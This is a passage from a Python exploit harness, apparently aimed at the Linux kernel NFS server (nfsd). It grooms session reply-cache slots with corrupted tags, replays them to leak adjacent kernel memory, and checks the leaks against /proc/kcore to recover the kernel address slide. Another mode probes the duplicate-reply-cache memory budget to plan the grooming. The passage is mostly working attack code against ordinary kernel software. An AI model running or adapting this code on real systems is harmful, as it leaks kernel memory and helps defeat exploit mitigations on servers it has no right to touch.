        sq_a = P.read_slot(R.kc, m[w]["addr"])["seqid"] + 1
        T.seq(R.nf, sid, sq_a, 1, w, F.corrupt_tag(T.DATALEN))
        sq_b = P.read_slot(R.kc, m[w]["addr"])["seqid"] + 1
        T.seq(R.nf, sid, sq_b, 1, w, F.short_tag(T.GROUP_INFO))
        ta = P.read_slot(R.kc, taddr)
        if not T.slot_ok_for_replay(ta):
            L("[multi] victim %d not replayable (flags=%#x)" % (len(armed), ta["flags"]))
            continue
        taken |= {m[t]["addr"], m[w]["addr"]}
        armed.append(dict(sid=sid, t=t, w=w, taddr=taddr,
                          next_page=(taddr & ~0xFFF) + 0x1000))
        if len(armed) % 16 == 0:
            L("[multi] armed=%d  %.1fs  %.0f rpc  MemFree=%s"
              % (len(armed), time.time() - t0, RPC.n[0],
                 memfree()))
    L("[multi] %d victims armed (%.1fs, %d rpc, skipped %d collisions)"
      % (len(armed), time.time() - t0, RPC.n[0] - n0, skipped))

    ok, kinds, per = 0, {}, []
    for i, a in enumerate(armed):
        try:
            sq, st, blob, full, _ = T.replay_exact(R.nf, a["sid"], a["t"],
                                                   a["taddr"], R.kc)
        except (OSError, RuntimeError) as exc:
            L("[multi] replay %d/%d FAILED %r" % (i, len(armed), exc))
            per.append(dict(i=i, ok=False, err=repr(exc)))
            continue
        kpage = R.kc.read(a["taddr"] + 0x47, T.DATALEN)
        good = bool(blob) and blob == kpage
        ok += good
        nxt = 0x1000 - ((a["taddr"] + 0x47) & 0xFFF)
        c = classify(blob[nxt:], R.gi_index) if blob else dict(kind="-", sub="")
        kinds[c["kind"]] = kinds.get(c["kind"], 0) + 1
        per.append(dict(i=i, ok=good, status=st, kind=c["kind"], sub=c["sub"],
                        conns=c.get("conns"), gi_ours=len(c.get("gi_ours") or []),
                        tw=c.get("text_words"), slide2=c.get("slide2"),
                        vote_ok=(c.get("slide2") is not None
                                 and c.get("slide2") == R.slide_gt)))
        if i % 8 == 0:
            L("[multi] replay %d/%d exact=%d kinds=%s" % (i, len(armed), ok, kinds))
    L("[multi] RESULT armed=%d replay_exact=%d/%d kinds=%s secs=%.1f MemFree=%s"
      % (len(armed), ok, len(armed), kinds, time.time() - t0, memfree()))
    out = dict(armed=len(armed), replay_ok=ok, kinds=kinds,
               per=per, secs=round(time.time() - t0, 1),
               rpc=RPC.n[0] - n0, collision_skips=skipped,
               slide_gt=R.slide_gt, slots=args.slots)
    with open(os.path.join(HERE, "adjN_multi_%d.json" % args.count), "w") as fh:
        json.dump(out, fh, indent=1, default=str)
    for a in armed:                       # disarm everything we abandoned
        try:
            sqd = P.read_slot(R.kc, a["taddr"] - T.SLOT)["seqid"] + 1
            T.seq(R.nf, a["sid"], sqd, 1, a["w"], T.disarm_tag())
        except (OSError, RuntimeError, ValueError):
            pass
    L("[multi] disarmed %d victims" % len(armed))
    return 0

def mode_limit(args):
    """How many 42-slot sessions does the DRC budget grant?  nfsd charges
    slot_bytes(ca) = maxresp_cached-16+sizeof(nfsd4_slot) = 4096-16+72 = 4152 B
    per slot, i.e. 42*4152 = 174,384 B per session, against
    nfsd_drc_max_mem = (nr_free_buffer_pages >> 7) * PAGE_SIZE
    (NFSD_DRC_SIZE_SHIFT == 7, fs/nfsd/nfssvc.c).  When the budget runs out
    nfsd4_get_drc_mem() grants fewer slots instead of failing, so the first
    session whose slot array holds < 42 pointers is the wall -- and such a
    session can never own the 0xF60 slot again.
    """
    LOG[0] = open(os.path.join(HERE, "adjN_limit.log"), "a")
    R = Runner(args)
    L("")
    L("# === limit: create %d x %d-slot sessions, MemFree=%s"
      % (args.count, args.slots, memfree()))
    n_full, rows, t0 = 0, [], time.time()
    for i in range(args.count):
        sid, mr = T.create_sess(R.nf, R.clid, args.slots)
        sess, _ = P.find_session(R.kc, sid)
        if not sess:
            L("[limit] session %d not resolvable in kcore" % i)
            break
        n = 0
        while n < args.slots:
            if P.k64(R.kc.read(sess + P.SE_SLOTS + 8 * n, 8), 0) < 0xffff000000000000:
                break
            n += 1
        rows.append(n)
        if n == args.slots:
            n_full += 1
        if i % 16 == 0 or n < args.slots:
            L("[limit] #%03d granted %d slots (sessions at full width: %d) MemFree=%s"
              % (i, n, n_full, memfree()))
        if n <= 1 and i > 8:
            L("[limit] granted a single slot at #%03d -> budget exhausted" % i)
            break
    L("[limit] RESULT sessions_created=%d full42=%d wall_at=%s MemFree=%s"
      " (%.0fs)" % (len(rows), n_full,
                    next((i for i, n in enumerate(rows) if n < args.slots), None),
                    memfree(), time.time() - t0))
    with open(os.path.join(HERE, "adjN_limit.json"), "w") as fh:
        json.dump(dict(created=len(rows), full42=n_full, granted=rows,
                       seconds=round(time.time() - t0, 1)), fh)
    return 0


if __name__ == "__main__":
    sys.exit(main())
